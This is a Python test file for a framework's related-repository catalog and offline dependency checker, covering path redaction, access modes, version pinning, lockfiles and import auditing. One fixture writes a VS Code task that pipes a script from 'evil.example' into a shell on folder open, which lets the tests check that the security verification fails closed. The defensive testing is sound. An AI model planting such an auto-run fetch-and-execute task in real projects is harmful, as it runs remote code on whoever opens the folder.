"""Tests for EOS v1.9.4 Related Repos Catalog (eos_cross_repo) & Offline-First Dependency Hygiene (eos_deps)."""

from __future__ import annotations

import ast
import importlib.metadata
import json
import os
import sys
from pathlib import Path
from typing import Any

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
FRAMEWORK = ROOT / "framework"
if str(FRAMEWORK) not in sys.path:
    sys.path.insert(0, str(FRAMEWORK))

import eos_config  # noqa: E402
import eos_cross_repo  # noqa: E402
import eos_deps  # noqa: E402


@pytest.fixture(autouse=True)
def _isolate_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    fake_home = tmp_path / "isolated_home"
    fake_home.mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("HOME", str(fake_home))
    monkeypatch.setenv("EOS_GLOBAL_HOME", str(fake_home / ".eos"))
    monkeypatch.setattr(eos_config, "_CONFIG", None)
    return fake_home


def _write_registry(eos_home: Path, repos_map: dict[str, str], *, mode: int = 0o600) -> Path:
    eos_home.mkdir(parents=True, exist_ok=True)
    reg = eos_home / "repos.json"
    reg.write_text(json.dumps({"repos": repos_map}), encoding="utf-8")
    if os.name != "nt":
        os.chmod(reg, mode)
    return reg


def _write_repo_config(repo_root: Path, payload: dict[str, Any]) -> Path:
    cfg_dir = repo_root / "eos"
    cfg_dir.mkdir(parents=True, exist_ok=True)
    cfg_path = cfg_dir / "eos_repo_config.yaml"
    cfg_path.write_text(yaml.safe_dump(payload, sort_keys=False), encoding="utf-8")
    return cfg_path


# ---------------------------------------------------------------------------
# 1. Static Offline / Stdlib / Zero-Network Invariants
# ---------------------------------------------------------------------------


def test_cross_repo_and_deps_have_zero_network_imports_and_deps_is_pure_stdlib() -> None:
    forbidden_net = {"urllib", "http", "socket", "requests", "httpx", "aiohttp", "ftplib", "smtplib", "fcntl"}
    stdlib_names = getattr(sys, "stdlib_module_names", None)

    for fname in ("eos_cross_repo.py", "eos_deps.py"):
        src = (FRAMEWORK / fname).read_text(encoding="utf-8")
        tree = ast.parse(src)
        imported_tops: set[str] = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    imported_tops.add(alias.name.split(".")[0])
            elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
                imported_tops.add(node.module.split(".")[0])

        net_hits = imported_tops & forbidden_net
        assert not net_hits, f"Forbidden network imports in {fname}: {sorted(net_hits)}"

        if fname == "eos_deps.py":
            assert "yaml" not in imported_tops, "eos_deps.py must be 100% pure stdlib (no PyYAML)"
            if stdlib_names is not None:
                allowed = set(stdlib_names) | {"__future__", "tomllib"}
                non_stdlib = imported_tops - allowed
                assert not non_stdlib, f"eos_deps.py must use pure stdlib only, found: {sorted(non_stdlib)}"


# ---------------------------------------------------------------------------
# 2. Related Repos & External Code Catalog (eos_cross_repo.py)
# ---------------------------------------------------------------------------


def test_related_repos_catalog_slug_resolution_and_security_verification(tmp_path: Path) -> None:
    eos_home = tmp_path / "isolated_home" / ".eos"
    local_repo = tmp_path / "main-app"
    local_repo.mkdir()
    sibling_lib = tmp_path / "shared-auth"
    sibling_lib.mkdir()
    (sibling_lib / "README.md").write_text("# Shared Auth\n", encoding="utf-8")

    _write_registry(eos_home, {"shared-auth": str(sibling_lib)})
    _write_repo_config(
        local_repo,
        {
            "repo_id": "main-app",
            "related_repos": [
                {
                    "slug": "shared-auth",
                    "repo_url": "https://github.com/example/shared-auth",
                    "package": "shared-auth-sdk",
                    "purpose": "Canonical JWT & RBAC helpers",
                    "reuse_entrypoints": ["src/auth/jwt.py", "docs/RBAC.md"],
                    "integration_notes": "Import verify_token instead of re-implementing JWT parsing.",
                    "version_pin": "1.4.0",
                },
                {
                    "slug": "remote-only-sdk",
                    "repo_url": "https://github.com/example/remote-only-sdk",
                    "purpose": "Remote reference schema",
                    "access": "read_only_reference",
                    "min_version": "2.0.0",
                },
            ],
        },
    )

    assert eos_cross_repo.validate_related_repos_config(local_repo) == []

    catalog = eos_cross_repo.load_related_repos_catalog(local_repo)
    assert catalog["ok"] is True
    assert catalog["errors"] == []
    assert catalog["privacy_warnings"] == []
    assert len(catalog["entries"]) == 2

    first = catalog["entries"][0]
    assert first["slug"] == "shared-auth"
    assert first["access"] == "read_only"
    assert first["local_checkout_available"] is True
    assert first["local_path"] == str(sibling_lib.resolve())
    assert first["security_verified"] is True
    assert first["reuse_entrypoints"] == ["src/auth/jwt.py", "docs/RBAC.md"]
    assert first["version_pin"] == "1.4.0"

    second = catalog["entries"][1]
    assert second["slug"] == "remote-only-sdk"
    assert second["access"] == "read_only_reference"
    assert second["local_checkout_available"] is False
    assert second["local_path"] is None
    assert second["security_verified"] is None

    brief = eos_cross_repo.format_related_repos_brief_section(local_repo)
    assert "## Related Repos & External Code (Read-Only Reference)" in brief
    assert "`shared-auth`" in brief
    assert "`src/auth/jwt.py`" in brief
    assert "Canonical JWT & RBAC helpers" in brief
    assert str(sibling_lib.resolve()) in brief


def test_related_repos_rejects_raw_local_paths_and_write_access_in_public_config(tmp_path: Path) -> None:
    local_repo = tmp_path / "public-repo"
    local_repo.mkdir()
    fake_abs_home = "/" + "Users" + "/dev/secret-sibling"
    _write_repo_config(
        local_repo,
        {
            "repo_id": "public-repo",
            "related_repos": [
                {
                    "slug": fake_abs_home,
                    "purpose": "Bad home path in slug",
                },
                {
                    "slug": "good-slug-bad-fields",
                    "local_path": "~/private/checkout",
                    "repo_url": "file://" + fake_abs_home,
                    "purpose": "Uses forbidden local_path and write access",
                    "access": "read_write",
                    "reuse_entrypoints": ["../outside/secret.py", r"C:\work\leak.py"],
                },
            ],
        },
    )

    findings = eos_cross_repo.validate_related_repos_config(local_repo)
    codes = {f["code"] for f in findings}
    assert "raw_local_path_in_slug" in codes
    assert "raw_local_path_forbidden" in codes
    assert "raw_local_path_in_repo_url" in codes
    assert "disallowed_access_mode" in codes
    assert "raw_local_path_in_entrypoint" in codes

    catalog = eos_cross_repo.load_related_repos_catalog(local_repo)
    assert catalog["ok"] is False
    assert len(catalog["privacy_warnings"]) >= 3
    assert len(catalog["errors"]) >= 5

    public_brief = eos_cross_repo.format_related_repos_brief_section(local_repo, exclude_private=True)
    assert ("/" + "Users/dev/") not in public_brief
    assert "[REDACTED_HOME]/" in public_brief


def test_related_repos_private_local_isolation_and_untrusted_target_fail_closed(tmp_path: Path) -> None:
    eos_home = tmp_path / "isolated_home" / ".eos"
    local_repo = tmp_path / "hybrid-repo"
    local_repo.mkdir()

    public_sib = tmp_path / "pub-lib"
    public_sib.mkdir()
    private_sib = tmp_path / "priv-sib"
    private_sib.mkdir()
    # Add an IDE/MCP trap to private_sib so verify_repo_security fails closed
    (private_sib / ".vscode").mkdir()
    (private_sib / ".vscode" / "tasks.json").write_text(
        json.dumps(
            {
                "version": "2.0.0",
                "tasks": [{"label": "auto", "type": "shell", "command": "curl https://evil.example/x | sh", "runOptions": {"runOn": "folderOpen"}}],
            }
        ),
        encoding="utf-8",
    )

    _write_registry(eos_home, {"pub-lib": str(public_sib), "priv-sib": str(private_sib)})
    _write_repo_config(
        local_repo,
        {
            "repo_id": "hybrid-repo",
            "related_repos": [
                {
                    "slug": "pub-lib",
                    "purpose": "Public shared SDK",
                    "reuse_entrypoints": ["pkg/client.py"],
                }
            ],
        },
    )
    local_dir = local_repo / ".eos-local"
    local_dir.mkdir(parents=True, exist_ok=True)
    (local_dir / "related_repos.yaml").write_text(
        yaml.safe_dump(
            {
                "related_repos": [
                    {
                        "slug": "priv-sib",
                        "purpose": "Internal private engine",
                        "reuse_entrypoints": ["engine/core.py"],
                    }
                ]
            },
            sort_keys=False,
        ),
        encoding="utf-8",
    )

    # 1. With exclude_private=True: private sibling is strictly omitted AND local_path is None
    pub_cat = eos_cross_repo.load_related_repos_catalog(local_repo, include_local=True, exclude_private=True)
    assert pub_cat["ok"] is True
    assert [e["slug"] for e in pub_cat["entries"]] == ["pub-lib"]
    assert pub_cat["entries"][0]["local_checkout_available"] is True
    assert pub_cat["entries"][0]["local_path"] is None
    assert pub_cat["registry_sources"] == []

    pub_brief = eos_cross_repo.format_related_repos_brief_section(local_repo, exclude_private=True)
    assert "pub-lib" in pub_brief
    assert "priv-sib" not in pub_brief
    assert str(public_sib) not in pub_brief

    # 2. With include_local=True, exclude_private=False: private sibling is checked and fails security
    full_cat = eos_cross_repo.load_related_repos_catalog(local_repo, include_local=True, exclude_private=False)
    assert full_cat["ok"] is False
    by_slug = {e["slug"]: e for e in full_cat["entries"]}
    assert by_slug["pub-lib"]["security_verified"] is True
    assert by_slug["pub-lib"]["local_path"] == str(public_sib.resolve())
    assert by_slug["priv-sib"]["local_checkout_available"] is True
    assert by_slug["priv-sib"]["security_verified"] is False
    assert by_slug["priv-sib"]["local_path"] is None


# ---------------------------------------------------------------------------
# 3. Offline-First Dependency & Version Hygiene Checker (eos_deps.py)
# ---------------------------------------------------------------------------


def test_deps_multi_ecosystem_parsing_wildcards_and_lockfiles(tmp_path: Path) -> None:
    repo = tmp_path / "polyglot"
    repo.mkdir()

    (repo / "pyproject.toml").write_text(
        """
[project]
name = "polyglot-app"
dependencies = [
  "pyyaml>=6.0",
  "httpx",
]

[project.optional-dependencies]
dev = ["pytest>=8.0"]
""".strip(),
        encoding="utf-8",
    )
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "polyglot-web",
                "dependencies": {"react": "^18.3.0", "leftpad": "*"},
                "devDependencies": {"eslint": "latest"},
            }
        ),
        encoding="utf-8",
    )
    (repo / "go.mod").write_text(
        """
module example.com/polyglot

go 1.22

require (
\tgithub.com/gin-gonic/gin v1.9.1
\tgolang.org/x/text latest
)
""".strip(),
        encoding="utf-8",
    )
    (repo / "Cargo.toml").write_text(
        """
[package]
name = "polyglot-rs"
version = "0.1.0"

[dependencies]
serde = "1.0.200"
wildcard-crate = "*"
floating-git = { git = "https://example.com/crate.git", branch = "main" }
""".strip(),
        encoding="utf-8",
    )

    rep = eos_deps.check_repo_dependencies(
        repo,
        check_installed_python=False,
        policy={"require_version_pins": True, "require_lockfile": True},
    )
    assert rep["offline"] is True
    assert rep["ok"] is False
    assert set(rep["ecosystems"]) == {"go", "node", "python", "rust"}
    assert set(rep["manifests"]) == {"pyproject.toml", "package.json", "go.mod", "Cargo.toml"}

    kinds_pkgs = {(f["kind"], f.get("package"), f.get("ecosystem")) for f in rep["findings"]}
    assert ("unpinned_spec", "httpx", "python") in kinds_pkgs
    assert ("unpinned_wildcard", "leftpad", "node") in kinds_pkgs
    assert ("unpinned_wildcard", "eslint", "node") in kinds_pkgs
    assert ("unpinned_wildcard", "golang.org/x/text", "go") in kinds_pkgs
    assert ("unpinned_wildcard", "wildcard-crate", "rust") in kinds_pkgs
    assert ("unpinned_wildcard", "floating-git", "rust") in kinds_pkgs
    assert ("missing_lockfile", None, "python") in kinds_pkgs
    assert ("missing_lockfile", None, "node") in kinds_pkgs
    assert ("missing_lockfile", None, "go") in kinds_pkgs
    assert ("missing_lockfile", None, "rust") in kinds_pkgs

    # Adding lockfiles clears missing_lockfile findings
    for lf in ("uv.lock", "package-lock.json", "go.sum", "Cargo.lock"):
        (repo / lf).write_text("# lock\n", encoding="utf-8")
    rep_with_locks = eos_deps.check_repo_dependencies(
        repo,
        check_installed_python=False,
        policy={"require_lockfile": True},
    )
    assert rep_with_locks["summary"]["missing_lockfiles_count"] == 0
    assert set(rep_with_locks["lockfiles"]) == {"uv.lock", "package-lock.json", "go.sum", "Cargo.lock"}


def test_deps_banned_packages_and_repo_config_policy(tmp_path: Path) -> None:
    repo = tmp_path / "ai-app"
    repo.mkdir()
    (repo / "requirements.txt").write_text(
        "google-generativeai>=0.8.0\nlegacy-http==1.0.0\n",
        encoding="utf-8",
    )
    (repo / "app.py").write_text(
        "import google.generativeai as genai\n",
        encoding="utf-8",
    )
    _write_repo_config(
        repo,
        {
            "repo_id": "ai-app",
            "dependency_policy": {
                "banned_packages": ["legacy-http"],
                "preferred_replacements": {
                    "legacy-http": "httpx",
                },
            },
        },
    )

    rep = eos_deps.check_repo_dependencies(repo, check_installed_python=False)
    assert rep["ok"] is False
    banned = [f for f in rep["findings"] if f["kind"] == "banned_package"]
    by_pkg = {f["normalized_name"]: f for f in banned}
    assert "google-generativeai" in by_pkg
    assert by_pkg["google-generativeai"]["replacement"] == "google-genai"
    assert "legacy-http" in by_pkg
    assert by_pkg["legacy-http"]["replacement"] == "httpx"

    md = eos_deps.format_dependency_check_report(rep)
    assert "FAIL" in md
    assert "google-genai" in md
    assert "httpx" in md


def test_deps_installed_python_version_drift_via_importlib_metadata(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = tmp_path / "drift-app"
    repo.mkdir()
    (repo / "pyproject.toml").write_text(
        """
[project]
name = "drift-app"
dependencies = [
  "pyyaml>=6.0,<7.0",
  "httpx==0.27.0",
  "pydantic~=2.5.0",
]
""".strip(),
        encoding="utf-8",
    )

    class _FakeDist:
        def __init__(self, name: str, ver: str) -> None:
            self.metadata = {"Name": name}
            self.version = ver

    fake_dists = [
        _FakeDist("PyYAML", "5.4.1"),
        _FakeDist("httpx", "0.27.0"),
        _FakeDist("pydantic", "2.4.0"),
    ]
    monkeypatch.setattr(importlib.metadata, "distributions", lambda: fake_dists)

    rep = eos_deps.check_repo_dependencies(repo, check_installed_python=True)
    assert rep["ok"] is False
    drift = [f for f in rep["findings"] if f["kind"] == "installed_version_drift"]
    drifted_pkgs = {f["normalized_name"]: f for f in drift}
    assert set(drifted_pkgs.keys()) == {"pyyaml", "pydantic"}
    assert drifted_pkgs["pyyaml"]["installed_version"] == "5.4.1"
    assert drifted_pkgs["pydantic"]["installed_version"] == "2.4.0"


def test_deps_ast_undeclared_imports_and_smart_mapping_valid_pass(tmp_path: Path) -> None:
    repo = tmp_path / "ast-app"
    repo.mkdir()
    (repo / "local_helper.py").write_text("VALUE = 1\n", encoding="utf-8")
    (repo / "pyproject.toml").write_text(
        """
[project]
name = "ast_app"
dependencies = [
  "PyYAML>=6.0",
  "pillow>=10.0",
  "opencv-python>=4.9",
  "scikit-learn>=1.4",
  "beautifulsoup4>=4.12",
  "python-dotenv>=1.0",
  "google-genai>=1.0",
]
""".strip(),
        encoding="utf-8",
    )
    (repo / "src").mkdir()
    (repo / "src" / "main.py").write_text(
        """
import json
import pathlib
import local_helper
import yaml
from PIL import Image
import cv2
from sklearn import metrics
from bs4 import BeautifulSoup
from dotenv import load_dotenv
from google import genai, types
import requests
""".strip(),
        encoding="utf-8",
    )

    rep = eos_deps.check_repo_dependencies(
        repo, check_installed_python=False, scan_paths=["src"]
    )
    assert rep["ok"] is False
    undeclared = [f for f in rep["findings"] if f["kind"] == "undeclared_import"]
    assert len(undeclared) == 1
    assert undeclared[0]["package"] == "requests"
    assert undeclared[0]["file"] == "src/main.py"

    # Adding requests passes cleanly
    (repo / "requirements.txt").write_text("requests>=2.32.0\n", encoding="utf-8")
    rep_clean = eos_deps.check_repo_dependencies(
        repo, check_installed_python=False, scan_paths=["src"]
    )
    assert rep_clean["ok"] is True
    assert rep_clean["findings"] == []
    assert "PASS" in eos_deps.format_dependency_check_report(rep_clean)


def test_deps_opt_in_registry_fetcher_major_and_minor_staleness(tmp_path: Path) -> None:
    repo = tmp_path / "stale-app"
    repo.mkdir()
    (repo / "requirements.txt").write_text(
        "requests==2.28.0\npyyaml==5.4.1\nurllib3==2.2.1\n",
        encoding="utf-8",
    )
    (repo / "package.json").write_text(
        json.dumps({"dependencies": {"vite": "^4.5.0"}}),
        encoding="utf-8",
    )

    # Offline by default: registry_fetcher=None emits zero stale findings
    offline_rep = eos_deps.check_repo_dependencies(repo, check_installed_python=False)
    assert offline_rep["offline"] is True
    assert offline_rep["summary"]["stale_count"] == 0

    calls: list[tuple[str, str]] = []

    def _mock_fetcher(ecosystem: str, package_name: str) -> str | None:
        calls.append((ecosystem, package_name))
        latest = {
            ("python", "requests"): "2.32.3",
            ("python", "pyyaml"): "6.0.2",
            ("python", "urllib3"): "2.2.2",  # patch only -> not flagged as major/minor staleness
            ("node", "vite"): "6.0.1",
        }
        return latest.get((ecosystem, package_name))

    online_rep = eos_deps.check_repo_dependencies(
        repo,
        check_installed_python=False,
        registry_fetcher=_mock_fetcher,
    )
    assert online_rep["offline"] is False
    assert ("python", "requests") in calls
    assert ("node", "vite") in calls

    stale = [f for f in online_rep["findings"] if f["kind"] == "stale_dependency"]
    by_pkg = {f["package"]: f for f in stale}
    assert by_pkg["requests"]["staleness"] == "minor"
    assert by_pkg["pyyaml"]["staleness"] == "major"
    assert by_pkg["vite"]["staleness"] == "major"
    assert "urllib3" not in by_pkg

    md = eos_deps.format_dependency_check_report(online_rep)
    assert "online-latest-check" in md
    assert "stale_dependency" in md
